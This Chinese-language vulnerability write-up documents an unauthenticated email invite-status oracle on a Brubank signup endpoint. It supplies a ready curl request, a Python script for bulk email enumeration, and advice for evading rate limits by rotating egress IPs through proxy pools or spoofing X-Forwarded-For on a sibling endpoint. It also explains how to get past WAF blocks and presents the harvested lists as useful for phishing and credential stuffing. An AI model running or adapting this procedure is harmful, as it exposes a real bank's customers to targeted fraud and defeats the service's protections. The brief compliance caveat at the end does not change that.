# Brubank endpoint1 POST /signup 未授权 hasInvite 邮箱邀请状态 oracle

> 同族目标：Go 写的注册/登录网关（`x-source: bb`，Azure Front Door / App Gateway 前置），
> 同名服务上还有 `/startup`、`/startup/dni`、`/startup/recover/start`、`/login/request-token` 一组未授权端点。
> 本条只讲 `/signup` 这一个**邮箱邀请状态**分叉。

## 一句话
`POST /signup` 不需要账号/Cookie/Token/验证码/CSRF，只提交 `emailAddress`，就返回
`{"hasInvite":<bool>,"signUp":false}`。`hasInvite` 精确表示「该邮箱是否已被 Brubank 邀请」，
等于把内部邀请名单做成了公开的布尔查询接口。

## 前置条件
1. 网关公网可达：`https://endpoint1.<domain>/signup`。
2. **必须直连**：本机挂 fake-ip/企业代理时 `curl --noproxy '*'`，Python 用 `requests` 时 `session.trust_env = False`；
   否则代理页会造出假 200/假 body（这类目标的第一误报源）。
3. 无需任何凭据；一个待查询的邮箱即可。

## 请求（单发定性，30 秒）
```
POST /signup HTTP/2
Host: endpoint1.<domain>
Content-Type: application/x-www-form-urlencoded

emailAddress=<待查邮箱>
```
```bash
curl -s --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
  -X POST 'https://endpoint1.<domain>/signup' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'emailAddress=<待查邮箱>'
```

## 判据
| 响应体 | 长度 | 含义 |
|---|---|---|
| `{"hasInvite":true,"signUp":false}` | 34 B | 该邮箱**已被邀请**（在邀请名单内） |
| `{"hasInvite":false,"signUp":false}` | 35 B | 该邮箱未被邀请 |

- 硬判据是 `hasInvite` 布尔值；长度只是快捷分叉：`true`(4 字母) 比 `false`(5 字母) **短 1 字节**，
  所以 **true=34B / false=35B 稳定可分**。不要死记绝对字节数（尾换行、压缩、代理注入都会变），
  以 `hasInvite` 字段为准，长度当快速标记。
- 两种结果都是 HTTP 200，**不能靠状态码区分**。
- 负控怎么做：一次请求即同时拿到答案，无需成对请求；但要先用一个确定无关的邮箱打一发，
  确认端点返回的是这套 JSON（而不是 FD 拦截页）。

## 批量枚举脚本（注意限流，见下节）
```python
import sys, time, requests
S = requests.Session(); S.trust_env = False          # 关键：不吃系统代理
URL = "https://endpoint1.<domain>/signup"
H = {"Content-Type": "application/x-www-form-urlencoded"}
for i, email in enumerate(sys.argv[1:]):
    r = S.post(URL, data={"emailAddress": email}, headers=H, timeout=15)
    tag = "INVITE" if '"hasInvite":true' in r.text else ("NO" if '"hasInvite":false' in r.text else "???")
    print(f"{email}\t{r.status_code}\t{len(r.content)}B\t{tag}\t{r.text[:80]}")
    if r.status_code == 429:
        print("  429 -> 换真实出口 IP 或等待窗口")
        break
    time.sleep(1)
```
跑法：`python3 signup_oracle.py a@x.com b@y.com ...`

## 限流（必读，否则会把 429 误判成"接口挂了"）
- 同一个**真实出口地址**连续打约 4~5 次后，开始返回
  `HTTP 429 {"errors":{"signup":[{"code":52,...}]}}`；窗口过后恢复 200。
- **`X-Forwarded-For` 不解除 `/signup` 的限流**（与同族 `/startup` 不同：后者按 XFF 记账，加 XFF 就能绕过）。
  本端点要换 **真实出口 IP**（代理池 / 多出口）才能继续批量，或按窗口节流。
- 换"被查询邮箱"不受该限流影响——限的是调用方，不是目标邮箱。

## 实测数据形态（脱敏）
- `emailAddress=info@<corp-domain>` → 200 / 34B / `{"hasInvite":true,"signUp":false}`（连续 2/2 稳定）
- 同域企业邮箱 `soporte@ / contacto@ / admin@ / prensa@ / rrhh@ / atencion@ / clientes@ / hola@ / legales@ / noreply@`
  → 全部 200 / 35B / `hasInvite:false`（说明 `hasInvite` **不是**"企业邮箱白名单"，
  而是按邮箱粒度的邀请状态，只有真正被邀请过的地址为 true）
- 随机第三方邮箱（`probe1@example.com`、`noexiste@mailinator.com` 等）→ 200 / 35B / false
- 限流实测：`info@` 短时间内多次请求后 429 `code 52`，加 XFF 仍是 429；窗口后恢复 200/true。

## 失败/误判排查
| 现象 | 原因 |
|---|---|
| 返回 HTML / 1484B 左右拦截页，带 `x-azure-ref` | Azure FD/WAF 拦截，不是接口不存在；换出口或降低速率 |
| 200 但 body 不是这套 JSON | 走了代理，拿到的是代理页/缓存页 → 加 `--noproxy '*'` / `trust_env=False` |
| 全量 false 且很快 429 | 已触发按真实源 IP 的限流；换出口 IP |
| 400 / 其它 code | 字段名必须是 `emailAddress`，且放 form body（不是 query，也不是 `email`） |
| 想用 XFF 续命却无效 | 本端点按真实源 IP 记账，XFF 不生效（与 `/startup` 相反） |

## 影响与边界
- **成立**：无凭据即可对任意邮箱做"是否被邀请"的布尔查询；可批量筛出被邀请地址
  （通常对应真实客户/在途开户/推荐名单），为定向钓鱼、社工、撞库目标筛选提供高价值名单。
- **未升级**：该响应只给 `hasInvite`/`signUp` 两个布尔，没有邮箱回显、没有 token、没有账号数据；
  不要把它写成"账号接管"或"信息泄露全量用户"。
- **合规**：只对少量自控邮箱 + 公开企业邮箱做定性证明，不要拿真实客户邮箱大批量刷。